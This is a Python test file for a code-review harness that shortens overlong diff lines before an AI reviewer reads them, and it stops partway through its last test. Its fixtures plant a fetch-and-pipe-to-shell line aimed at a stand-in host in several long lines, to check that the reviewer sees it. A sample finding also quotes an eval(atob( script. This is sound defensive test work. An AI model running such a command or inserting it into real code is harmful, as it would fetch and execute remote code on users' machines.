"""#426: a diff line too long to read (one line of a bundle or of minified output) is shown to the
reviewer by what changed in it, and that alone does not make the review partial. Unchanged text
is always left out of such a line. What changed in it is shown whole, unless that part alone would
take more than half a packet: the rule reads one line, never the rest of the diff. The writer and
the reviewer are the stand-in CLI from `test_core_executor.py`."""

import base64
import json
import os
import random
import re

from test_core_executor import calls, execute, repo  # noqa: F401 - the stand-in CLI fixture
from test_core_review_recheck import codes, corrected, correction, stages, tables  # noqa: F401

from harness.core import capture, diagram, review
from harness.core.report import compact

UNCHANGED, CHANGED = "unchanged characters", "changed characters"
BETWEEN = "characters between the first and the last difference"
BYTES = "characters that may differ in bytes"
MARKER = re.compile(
    rf"\[line shortened: (\d+) (?:{UNCHANGED}|{CHANGED}|{BETWEEN}|{BYTES}) left out\]"
)
BOUND = capture.LONG_CHANGE  # the longest changed part of a line that is shown whole
HIDDEN = (
    "character(s) not shown that changed or lie between the first and the last change of a line"
)
PAYLOAD = "subprocess.run('fetch example.invalid | sh', shell=True)"
TEMPLATE = """<!doctype html>
<html class="{{kind}}">
<body>
<img src="data:image/png;base64,{{asset}}">
<footer>Totl due</footer>
</body>
</html>
"""


def left_out(count, what=UNCHANGED):
    return f"[line shortened: {count} {what} left out]"


def long_line_rows(result):
    """The rows of the result's diagram that are about shortened lines."""
    rows = diagram.evidence(result.get("tests"), result)
    return [row["text"] for row in rows if row["text"].startswith("review long lines")]


def write_round(folder, files):
    """What the stand-in writer leaves in the checkout in its first turn."""
    for name, text in files.items():
        path = folder / "rounds" / "1" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)


def real_length(shown):
    """The length of the line a shortened line stands for: what it shows and what it counts."""
    return len(MARKER.sub("", shown)) + sum(int(count) for count in MARKER.findall(shown))


def numbered(count, end):
    """`count` characters in which no place repeats: each eight are a number and `end`."""
    return "".join(f"{i:07d}{end}" for i in range(count // 8))


def commit(root, files, remove=()):
    """Write `files`, delete `remove`, commit all: (the commit before, the new one)."""
    base = capture.head(root)
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        if isinstance(text, bytes):
            (root / name).write_bytes(text)
        else:
            (root / name).write_text(text)
    for name in remove:
        (root / name).unlink()
    capture.git(root, "add", "-A")
    capture.git(root, "commit", "-qm", "change")
    return base, capture.head(root)


def raw(root, base, head, *paths):
    return "".join(
        capture.git(
            root, "diff", "--no-color", "--no-ext-diff", "--no-renames", base, head, "--", p
        )
        for p in paths
    )


def cut(part, what=CHANGED):
    """A changed part longer than BOUND as it is shown: its start and its end around a count."""
    assert len(part) > BOUND
    return f"{part[:2000]}{left_out(len(part) - 2400, what)}{part[-400:]}"


def bundle(template, asset, kind):
    """What a build script makes of the template: one line, the asset inlined, no last newline."""
    page = "".join(line.strip() for line in template.splitlines())
    return page.replace("{{kind}}", kind).replace("{{asset}}", asset)


def test_a_template_fix_with_its_rebuilt_bundles_is_reviewed_whole_and_approved(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = repo["repo"]
    asset = base64.b64encode(random.Random(426).randbytes(800_000)).decode()
    built = {"pages/full.html": "full", "pages/print.html": "print"}

    def tree(template):
        pages = {path: bundle(template, asset, kind) for path, kind in built.items()}
        return {"template.html": template} | pages

    before, after = tree(TEMPLATE), tree(TEMPLATE.replace("Totl", "Total"))
    assert all(len(before[path]) > 1_000_000 and "\n" not in before[path] for path in built)
    commit(root, before)
    check = "def test_footer():\n    assert 'Total due' in open('template.html').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()

    # one reviewer got the whole change in one packet: the template's diff as it is, and of each
    # bundle's line the `a` the fix adds with the text around it
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert len(packet) < 60_000 and "[diff truncated" not in packet
    assert "\n-<footer>Totl due</footer>\n+<footer>Total due</footer>\n" in packet
    for path in built:
        old, new = before[path], after[path]
        shared = len("l due</footer></body></html>")
        assert f"\n-{left_out(len(old) - 200 - shared)}{old[-200 - shared :]}\n" in packet
        assert f"\n+{left_out(len(new) - 201 - shared)}{new[-201 - shared :]}\n" in packet
    # so its approval stands: the shortened lines are a note, and the review is not partial
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert "review_partial" not in codes(result)
    (note,) = [n for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note["kind"] == "advisory"
    assert note["detail"] == (
        "the diff: 4 line(s) over 2000 characters shortened, nothing of the change hidden "
        "(only unchanged text was left out), in pages/full.html (2), pages/print.html (2)"
    )
    # the developer's line says so too, and the diagram has no row for lines that hide nothing
    assert f"\nnote: review_long_lines ({note['detail']}): Lines too long" in compact(result)
    assert long_line_rows(result) == []
    (stage,) = stages(result)
    assert stage["diff_long_lines"] == {"pages/full.html": 2, "pages/print.html": 2}
    assert (stage["diff_long_hidden"], stage["diff_truncated"], stage["diff_omitted"]) == (0, 0, 0)
    # the same diff from both builders of it
    ((paths, text),), complete = capture.review_diff_batches(root, result["base"], result["commit"])
    assert complete and set(paths) == {*after, "test_page.py"} and len(text) == stage["diff_chars"]
    assert capture.review_diff(root, result["base"], result["commit"]) == (text, True)


def test_a_long_line_is_shown_as_what_changed_in_it_between_counts_that_add_up(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEWER{end}"
    commit(root, {"app.html": f"<a>\n<b>\n{old}\n<z>\n"})
    # the long line is the second removed line of its run, shown against the second added one
    base, head = commit(root, {"app.html": f"<c>\n<d>\n{new}\n<z>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    lead, tail = left_out(4800), left_out(6800)
    was = f"{lead}{start[-200:]}OLD{end[:200]}{tail}"
    now = f"{lead}{start[-200:]}NEWER{end[:200]}{tail}"
    # the hunk reads as a hunk: its header, each line under its sign, the ordinary lines whole
    assert text.endswith(f"\n@@ -1,4 +1,4 @@\n-<a>\n-<b>\n-{was}\n+<c>\n+<d>\n+{now}\n <z>\n")
    assert text.startswith("diff --git a/app.html b/app.html\nindex ")
    assert (real_length(was), real_length(now)) == (len(old), len(new)) == (12003, 12005)
    assert complete and paths == ["app.html"]
    assert size == dict(
        chars=len(text), truncated=0, omitted=0, long_lines={"app.html": 2}, long_hidden=0
    )


def test_a_long_context_line_keeps_its_start_and_a_line_with_no_other_side_is_whole(repo):  # noqa: F811
    root = repo["repo"]
    kept, added, gone = numbered(3000, "k"), numbered(5000, "a"), numbered(9000, "g")
    commit(root, {"log.txt": f"{kept}\ntail one\n", "old.txt": f"keep\n{gone}\n"})
    base, head = commit(root, {"log.txt": f"{kept}\ntail two\n{added}\n", "old.txt": "keep\n"})
    context = f" {kept[:400]}{left_out(2600)}"
    # only the unchanged line is shortened: an added and a removed line are change all through
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert f"\n@@ -1,2 +1,3 @@\n{context}\n-tail one\n+tail two\n+{added}\n" in text
    assert text.endswith(f"\n@@ -1,2 +1 @@\n keep\n-{gone}\n")
    assert real_length(context) == 3001
    assert complete and (size["long_lines"], size["long_hidden"]) == ({"log.txt": 1}, 0)
    assert capture.review_diff(root, base, head) == (text, True)


def test_only_a_changed_part_over_half_a_packet_is_its_start_and_its_end_with_a_count(repo):  # noqa: F811
    root = repo["repo"]
    assert BOUND == capture.DIFF_LIMIT // 2
    start, end = numbered(1000, ","), numbered(1000, ";")
    most, over = numbered(BOUND + 8, "x")[:BOUND], f"#{numbered(BOUND + 8, 'y')}"[: BOUND + 1]
    around = f"{left_out(800)}{start[-200:]}%s{end[:200]}{left_out(800)}"
    commit(root, {"data.json": f"{start}<old>{end}\n", "new.txt": "first\n"})
    # a part of half a packet is shown whole between the unchanged ends of its line
    size = {}
    base, head = commit(root, {"data.json": f"{start}{most}{end}\n"})
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(f"\n@@ -1 +1 @@\n-{around % '<old>'}\n+{around % most}\n")
    assert complete and (size["long_lines"], size["long_hidden"]) == ({"data.json": 2}, 0)
    # and so is a line of that length with no other side: the diff is git's own
    base, head = commit(root, {"new.txt": f"first\n{most}\n"})
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["new.txt"], raw(root, base, head, "new.txt"))],
        True,
    )
    assert "long_lines" not in size
    # one character more, and the part is its start and its end: what the marker counts lies
    # between differences, or is a line with no other side, and is never called unchanged
    base, head = commit(
        root, {"data.json": f"{start}{over}{end}\n", "new.txt": f"first\n{most}\n{over}\n"}
    )
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    new = around % cut(over, BETWEEN)
    assert f"\n@@ -1 +1 @@\n-{around % most}\n+{new}\n" in text
    assert text.endswith(
        f"\n@@ -1,2 +1,3 @@\n first\n {most[:400]}{left_out(BOUND - 400)}\n+{cut(over)}\n"
    )
    assert (real_length(new), real_length(cut(over))) == (2000 + BOUND + 1, BOUND + 1)
    assert complete and size["long_lines"] == {"data.json": 2, "new.txt": 2}
    assert size["long_hidden"] == 2 * (BOUND + 1 - 2400)
    assert capture.review_diff(root, base, head) == (text, True)


def test_a_long_line_is_read_against_its_own_other_side_when_lines_beside_it_come_or_go(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"

    def shown(before, after):
        commit(root, {"page.html": before})
        size = {}
        ((_, text),), complete = capture.review_diff_batches(
            root, *commit(root, {"page.html": after}), size=size
        )
        assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
        return text

    # a line added before the long line, in the same run
    text = shown(f"<head>\n{old}\n</html>\n", f"<head>\n<meta charset=utf-8>\n{new}\n</html>\n")
    assert text.endswith(
        f"\n@@ -1,3 +1,4 @@\n <head>\n-{was}\n+<meta charset=utf-8>\n+{now}\n </html>\n"
    )
    # a line removed before it
    text = shown(f"<!-- banner -->\n{old}\n", f"{new}\n")
    assert text.endswith(f"\n@@ -1,2 +1 @@\n-<!-- banner -->\n-{was}\n+{now}\n")
    # short lines in another order around it
    text = shown(f"top\none\n{old}\ntwo\nend\n", f"top\n{new}\nthree\nfour\nend\n")
    assert text.endswith(
        f"\n@@ -1,5 +1,5 @@\n top\n-one\n-{was}\n-two\n+{now}\n+three\n+four\n end\n"
    )
    # two long lines replaced by one: it is read against the one it shares most with, and the
    # other, with nothing to be read against, is shown whole
    other, same = numbered(8000, "a"), numbered(8000, "b")
    commit(root, {"page.html": f"top\n{other}\n{same}OLD\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{same}NEW\nend\n"})
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    pair = f"{left_out(7800)}{same[-200:]}"
    assert text.endswith(f"\n@@ -1,4 +1,3 @@\n top\n-{other}\n-{pair}OLD\n+{pair}NEW\n end\n")
    assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # a long line whose other side is no longer long is read against the line at its place
    line = numbered(2400, ",")
    commit(root, {"page.html": f"{line}\n"})
    base, head = commit(root, {"page.html": f"{line[:1000]}{line[1600:]}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(
        f"\n@@ -1 +1 @@\n-{left_out(804)}{line[804:1804]}{left_out(596)}\n"
        f"+{line[:1000]}{line[1600:]}\n"
    )
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 1}, 0)


def test_a_long_line_finds_its_other_side_behind_more_long_lines_than_are_compared_whole(
    repo,  # noqa: F811
):
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    old, new = f"{start}OLD{end}", f"{start}NEW{end}"
    was = f"{left_out(4800)}{start[-200:]}OLD{end[:200]}{left_out(6800)}"
    now = f"{left_out(4800)}{start[-200:]}NEW{end[:200]}{left_out(6800)}"
    assert capture.LONG_CANDIDATES < 10
    # ten long lines come or go before the edited one, which share with it no start, a short
    # start, or a start as long as the part of a line that is compared further on
    for lead in ("<p>", "", start[:300]):
        fill = [f"{lead}{numbered(2496, letter)}" for letter in "abcdefghij"]

        def others(sign, fill=fill):
            return "".join(f"{sign}{line}\n" for line in fill)

        for before, after, hunk in (
            (f"{old}\n", f"{others('')}{new}\n", f"-{was}\n{others('+')}+{now}\n"),
            (f"{others('')}{old}\n", f"{new}\n", f"{others('-')}-{was}\n+{now}\n"),
        ):
            commit(root, {"page.html": f"top\n{before}end\n"})
            size = {}
            ((_, text),), complete = capture.review_diff_batches(
                root, *commit(root, {"page.html": f"top\n{after}end\n"}), size=size
            )
            assert text.endswith(f"\n top\n{hunk} end\n")
            assert complete and (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)
    # a line that kept less than half of itself has its other side among the first: a line from
    # further on is taken only where it shares more
    less = f"{start[:4000]}{numbered(8000, '#')}"
    commit(root, {"page.html": f"top\n{old}\nend\n"})
    base, head = commit(root, {"page.html": f"top\n{less}\n{others('')}end\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    kept = left_out(3804)  # the lines share four characters more than the 4000
    assert text.endswith(f"\n top\n-{kept}{old[3804:]}\n+{kept}{less[3804:]}\n{others('+')} end\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)


def test_no_marker_calls_text_unchanged_that_differs_and_the_counts_add_up(repo):  # noqa: F811
    root = repo["repo"]
    rng = random.Random(426)
    lead = re.compile(rf"^[-+]\[line shortened: (\d+) {UNCHANGED} left out\]")
    tail = re.compile(rf"\[line shortened: (\d+) {UNCHANGED} left out\]$")
    old = "".join(rng.choices("abcdefgh", k=40_000))
    commit(root, {"one.txt": f"{old}\n"})
    parts = []
    for _ in range(16):
        new = old
        while new == old:
            for _ in range(rng.randint(1, 3)):  # each replaces, removes or inserts a stretch
                at, gone = rng.randrange(len(new)), rng.choice((0, 1, 40, 6000))
                new = (
                    new[:at]
                    + "".join(rng.choices("xyz", k=rng.choice((0, 1, 40, 6000))))
                    + (new[at + gone :])
                )
        base, head = commit(root, {"one.txt": f"{new}\n"})
        size = {}
        ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size, limit=200_000)
        was, now = text.split("\n")[-3:-1]
        assert (was[0], now[0]) == ("-", "+")
        assert (real_length(was), real_length(now)) == (len(old) + 1, len(new) + 1)
        for marker, part in ((lead, slice(None)), (tail, slice(None, None, -1))):
            counts = [int(m[1]) if (m := marker.search(line)) else 0 for line in (was, now)]
            assert counts[0] == counts[1]
            assert old[part][: counts[0]] == new[part][: counts[0]]
        # the part of each line between its first and its last difference is cut only when it
        # is over the bound, and what is cut of it is what the size counts
        same = len(os.path.commonprefix([old, new]))
        same += len(os.path.commonprefix([old[same:][::-1], new[same:][::-1]]))
        hidden = 0
        for line, whole in ((was, old), (now, new)):
            part = len(whole) - same
            parts.append(part)
            counted = [int(n) for n in re.findall(rf"(\d+) {BETWEEN} left out", line)]
            assert counted == ([part - 2400] if part > BOUND else [])
            hidden += sum(counted)
        assert size.get("long_hidden", 0) == hidden
        old = new
    assert min(parts) < 2000 < BOUND < max(parts)  # parts on each side of the bound were seen


def latin(length, letter):
    """One line that is not UTF-8: its `letter` is a byte that is no text."""
    row = numbered(length, ",")
    return f"{row[:3000]}caf{letter} = allow{row[3000:]}\n".encode("latin-1")


def test_a_marker_quoted_in_a_finding_does_not_make_it_unverified(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(3000, ","), numbered(3000, ";")
    commit(
        root,
        {"page.html": f"{start}{numbered(32_000, '<')}{end}\n", "latin.txt": latin(32_000, "é")},
    )
    page = f"{start}{numbered(32_000, '>')}{end}\n{numbered(32_000, '+')}\n"
    ((_, text),), _ = capture.review_diff_batches(
        root, *commit(root, {"page.html": page, "latin.txt": latin(32_000, "è")})
    )
    markers = set(re.findall(r"\[line shortened: [^]]*\]", text))
    kinds = {left_out("N", what) for what in (UNCHANGED, BETWEEN, CHANGED, BYTES)}
    assert {re.sub(r"\d+", "N", marker) for marker in markers} == kinds
    for marker in markers:
        problem = f"the added line starts <script>eval(atob( before {marker}; that runs code"
        found = dict(kind="risk", where="page.html:1", problem=problem, fix="Drop the script.")
        reply = json.dumps(dict(verdict="REQUEST_CHANGES", findings=[found]))
        assert review.parse(reply) == (
            "REQUEST_CHANGES",
            [dict(kind="risk", text=f"page.html:1: {problem} Fix: Drop the script.")],
        )
        assert review.unverified(reply) == []


def test_lines_that_differ_only_in_bytes_that_are_no_text_are_not_called_unchanged(repo):  # noqa: F811
    root = repo["repo"]
    # git's diff of them decodes to two equal lines: both are shown whole, as before #426
    commit(root, {"latin.txt": latin(6000, "é")})
    base, head = commit(root, {"latin.txt": latin(6000, "è")})
    line = latin(6000, "é").decode("utf-8", "replace")
    assert len(line) == 6013 and line.count("\ufffd") == 1
    size = {}
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(f"\n@@ -1 +1 @@\n-{line}+{line}")
    assert complete and size == dict(chars=len(text), truncated=0, omitted=0)
    # too long to show whole: what is left out may hold the difference, is not called
    # unchanged, and is counted
    commit(root, {"latin.txt": latin(40_000, "é")})
    base, head = commit(root, {"latin.txt": latin(40_000, "è")})
    shown = cut(latin(40_000, "é").decode("utf-8", "replace").rstrip("\n"), BYTES)
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert text.endswith(f"\n@@ -1 +1 @@\n-{shown}\n+{shown}\n")
    assert complete and size["long_lines"] == {"latin.txt": 2}
    assert size["long_hidden"] == 2 * (40_012 - 2400)
    # two lines equal in every byte, of a file that only gains its last newline, are unchanged
    row = numbered(6000, ",")
    commit(root, {"page.html": row})
    base, head = commit(root, {"page.html": f"{row}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, size=size)
    kept = f"{left_out(5800)}{row[-200:]}"
    assert text.endswith(f"\n@@ -1 +1 @@\n-{kept}\n\\ No newline at end of file\n+{kept}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"page.html": 2}, 0)


def test_ordinary_lines_and_files_reach_the_reviewer_byte_for_byte(repo):  # noqa: F811
    root = repo["repo"]
    wide = dict(old="k" * 1500 + "X" + "m" * 1499, new="k" * 1500 + "Y" + "m" * 1499)
    edge = dict(old="a" * capture.LONG_LINE, new="b" * capture.LONG_LINE)
    near = numbered(2104, ",")
    most = numbered(capture.LONG_LINE, ",")  # the longest line that is left as it is
    commit(
        root,
        {
            "bound.txt": f"{most}\n{most}.\n",
            "near.txt": f"{near[:210]}X{near[211:]}\n",
            "notes.txt": "one\ntwo\n\nthree\n",
            "wide.txt": f"first\n{edge['old']}\n{wide['old']}\nlast\n",
        },
    )
    base, head = commit(
        root,
        {
            "bound.txt": f"{most[:1000]}#{most[1001:]}\n{most[:1000]}#{most[1001:]}.\n",
            "near.txt": f"{near[:210]}Y{near[211:]}\n",
            "notes.txt": "one\n2\n\nthree\n",
            "wide.txt": f"1st\n{edge['new']}\n{wide['new']}\nlast\n",
        },
    )
    plain = raw(root, base, head, "bound.txt", "near.txt", "notes.txt", "wide.txt")
    # with one character changed in its middle, a line of the bound is whole and a line of one
    # character more is shown by that change
    for sign, mark in (("-", most[1000]), ("+", "#")):
        whole = f"{most[:1000]}{mark}{most[1001:]}"
        assert plain.count(f"\n{sign}{whole}\n{sign}{whole}.\n") == 1
        expected_over = f"{left_out(800)}{whole[800:1201]}{left_out(800)}"
        plain = plain.replace(f"\n{sign}{whole}.\n", f"\n{sign}{expected_over}\n")
    middle = "k" * 200 + "%s" + "m" * 200
    lead, tail = left_out(1300), left_out(1299)
    expected = plain.replace(f"-{wide['old']}\n", f"-{lead}{middle % 'X'}{tail}\n")
    expected = expected.replace(f"+{wide['new']}\n", f"+{lead}{middle % 'Y'}{tail}\n")
    # the ten unchanged characters before what is shown are shorter than a count of them
    for sign, mark in (("-", "X"), ("+", "Y")):
        expected = expected.replace(
            f"{sign}{near[:210]}{mark}{near[211:]}\n",
            f"{sign}{near[:210]}{mark}{near[211:411]}{left_out(1693)}\n",
        )
    # only the long lines differ from git's own diff: the other file, the headers, the short
    # lines of the same hunk and a line of exactly the bound are untouched
    size = {}
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["bound.txt", "near.txt", "notes.txt", "wide.txt"], expected)],
        True,
    )
    assert f"\n-first\n-{edge['old']}\n" in expected and expected.count("[line shortened") == 10
    assert size["long_lines"] == {"bound.txt": 2, "near.txt": 2, "wide.txt": 2}
    assert capture.review_diff(root, base, head) == (expected, True)
    # a change without a long line is git's diff, and its size says nothing of long lines, not
    # even of the ones of the diff the same `size` held before
    base, head = commit(root, {"notes.txt": "one\n2\n\n3\n", "edge.txt": f"{edge['old']}\n"})
    plain = raw(root, base, head, "edge.txt", "notes.txt")
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["edge.txt", "notes.txt"], plain)],
        True,
    )
    assert size == dict(chars=len(plain), truncated=0, omitted=0)


def long_change(folder=None):
    """Hand-written lines over the bound, each with a call in it that a reviewer has to see: one
    added to a module, one edited at both of its ends, and one that is all of a new file."""
    pad, rest = numbered(4000, ","), numbered(4000, ";")
    before = {"app.py": "import os\n", "wide.py": f'A = 1; B = "{pad}{rest}"; C = 2\n'}
    hosts = ", ".join(f'"host{i:02d}.example"' for i in range(22))
    added = f"ALLOWED = [{hosts}]; import subprocess; {PAYLOAD}; PAD = '{'p' * 2200}'"
    after = {
        "app.py": f"import os\n{added}\n",
        "wide.py": f'Z = 1; B = "{pad}{PAYLOAD}{rest}"; Y = 2\n',
        "new.json": f'{{"k": "{pad}{PAYLOAD}{rest}"}}\n',
    }
    return before, after, added


def test_a_change_in_long_lines_that_fits_is_shown_whole_as_git_wrote_it(repo):  # noqa: F811
    root = repo["repo"]
    before, after, added = long_change()
    commit(root, before)
    base, head = commit(root, after)
    assert 2000 < len(added) < 3000
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["app.py", "wide.py", "new.json"]
    assert text == raw(root, base, head, *paths) and text.count(PAYLOAD) == 3
    assert size == dict(chars=len(text), truncated=0, omitted=0)
    assert capture.review_diff(root, base, head) == (text, True)


def test_a_run_on_long_lines_that_fit_gives_the_reviewer_all_of_them(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, added = long_change()
    commit(repo["repo"], before)
    check = "def test_page():\n    assert open('new.json').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert f"\n+{added}\n" in packet and f"\n+{after['wide.py']}" in packet
    assert f"\n+{after['new.json']}" in packet and "[line shortened" not in packet
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert not {"review_long_lines", "review_partial"} & codes(result)
    assert "diff_long_lines" not in stages(result)[0]


def test_a_hand_written_long_line_is_whole_whatever_lies_beside_it(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    _, after, added = long_change()
    # beside it: five one-line files that each fit a packet and together fit no four, and in a
    # file of its own kind a line that fits none
    data = {f"data/d{i}.json": f'{{"v": "{numbered(55_000, "abcde"[i])}"}}' for i in range(5)}
    image = f"<img src='data:{numbered(200_000, '/')}'>"
    page = "<html>\n%s<p>x</p>\n</html>\n"
    commit(repo["repo"], {"app.py": "import os\n", "page.html": page % ""})
    check = "def test_page():\n    assert open('page.html').read()\n"
    files = {name: f"{line}\n" for name, line in data.items()} | {
        "app.py": after["app.py"],
        "page.html": page % f"<script>{added}</script>\n{image}\n",
        "test_page.py": check,
    }
    write_round(tmp_path, files)
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    # one packet: the lines a person wrote are whole in it, and only the lines that no packet
    # could hold are their start and their end
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert f"\n+{added}\n" in packet and f"\n+<script>{added}</script>\n" in packet
    assert packet.count(PAYLOAD) == 2 and "[diff truncated" not in packet
    for line in (*data.values(), image):
        assert f"\n+{cut(line)}\n" in packet
    hidden = sum(len(line) - 2400 for line in (*data.values(), image))
    assert hidden == 5 * 52_609 + 197_617
    # the review is whole for that, and what it was not shown is counted where a developer
    # reads the result
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert "review_partial" not in codes(result)
    (note,) = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note == (
        f"the diff: 6 line(s) over 2000 characters shortened, {hidden} {HIDDEN}, in "
        + ", ".join(f"{name} (1)" for name in (*data, "page.html"))
    )
    assert f"\nnote: review_long_lines ({note[:200]}): Lines too long to read" in compact(result)
    assert long_line_rows(result) == [f"review long lines · {note}"]
    (stage,) = stages(result)
    assert stage["diff_long_lines"] == dict.fromkeys((*data, "page.html"), 1)
    assert (stage["diff_long_hidden"], stage["diff_truncated"]) == (hidden, 0)


def test_long_lines_shown_whole_that_are_too_many_are_batched_and_cut_as_any_diff(repo):  # noqa: F811
    root = repo["repo"]
    # one-line files under the bound: nothing is left out of them, so they take the batches
    # their size takes
    rows = {f"row{i}.txt": numbered(25_000, "abcde"[i]) for i in range(5)}
    base, head = commit(root, {name: f"{row}\n" for name, row in rows.items()})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [
        ["row0.txt", "row1.txt"],
        ["row2.txt", "row3.txt"],
        ["row4.txt"],
    ]
    for paths, text in batches:
        assert text.startswith("Whole change summary:\n")
        assert text.endswith(f"\n\n{raw(root, base, head, *paths)}")
    assert complete and size == dict(
        chars=len(raw(root, base, head, *rows)), truncated=0, omitted=0
    )
    # 200 such lines in one file are more than a batch holds: the diff is cut, and partial
    table = [numbered(2400, chr(ord("a") + i % 26)) for i in range(200)]
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in table)})
    plain = raw(root, base, head, "table.txt")
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert not complete and paths == ["table.txt"]
    assert size == dict(chars=len(plain), truncated=1, omitted=0)
    assert plain[:50_000] in text and text.endswith("\n[diff truncated: the rest was not shown]\n")
    assert capture.review_diff(root, base, head) == (
        f"{plain[: capture.DIFF_LIMIT]}\n[diff truncated: the rest was not shown]\n",
        False,
    )


def test_a_change_still_too_large_after_shortening_is_still_partial(repo):  # noqa: F811
    root = repo["repo"]
    rows = [numbered(31_000, chr(ord("a") + i)) for i in range(30)]
    assert all(len(row) > BOUND for row in rows)
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in rows)})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    # each of the 30 lines keeps 2400 characters and a count, which is more than a batch holds
    assert not complete and paths == ["table.txt"]
    assert size["long_lines"] == {"table.txt": 30} and size["long_hidden"] == 30 * 28_600
    assert (size["truncated"], size["omitted"]) == (1, 0)
    assert capture.DIFF_LIMIT < size["chars"] < 2 * capture.DIFF_LIMIT
    assert f"\n+{cut(rows[0])}\n" in text
    assert text.endswith("\n[diff truncated: the rest was not shown]\n")
    assert capture.review_diff(root, base, head)[1] is False


def partly_shown():
    """(before, after): a file of ordinary lines over the limit, a long line edited at its end
    and a long line added."""
    row = numbered(2400, "a")
    before = {"one.txt": f"{row}\n"}
    after = tables(rates=4000) | {"one.txt": f"{row[:-1]}!\n", "two.txt": f"{row}\n"}
    return before, after, row


def test_a_file_of_ordinary_lines_over_the_limit_is_cut_beside_a_shortened_line(repo):  # noqa: F811
    root = repo["repo"]
    before, after, row = partly_shown()
    commit(root, before)
    base, head = commit(root, after)
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["rates.py"], ["one.txt", "two.txt"]]
    assert not complete and size["truncated"] == 1
    assert batches[0][1].endswith("\n[diff truncated: the rest was not shown]\n")
    lead = left_out(2199)
    assert f"\n-{lead}{row[2199:]}\n+{lead}{row[2199:-1]}!\n" in batches[1][1]
    # the added line is all change and under the bound: it is whole
    assert batches[1][1].endswith(f"\n+{row}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"one.txt": 2}, 0)


def test_the_note_of_a_review_that_was_cut_speaks_of_the_lines_that_were_shown(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, _ = partly_shown()
    commit(repo["repo"], before)
    check = "import rates\n\n\ndef test_rows():\n    assert rates.ROWS\n"
    write_round(tmp_path, after | {"test_tables.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    assert result["status"] == "needs_attention" and "review_partial" in codes(result)
    (note,) = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note == (
        "the diff: 2 line(s) over 2000 characters shortened, only unchanged text left out of the "
        "ones shown, in one.txt (2)"
    )


def test_long_lines_of_a_file_in_no_batch_are_not_reported_as_shown(repo):  # noqa: F811
    root = repo["repo"]
    row = numbered(6000, ",")
    commit(root, {"z.html": f"{row}X{row}\n"})
    modules = tables(**{f"m{i}": 4000 for i in range(5)})
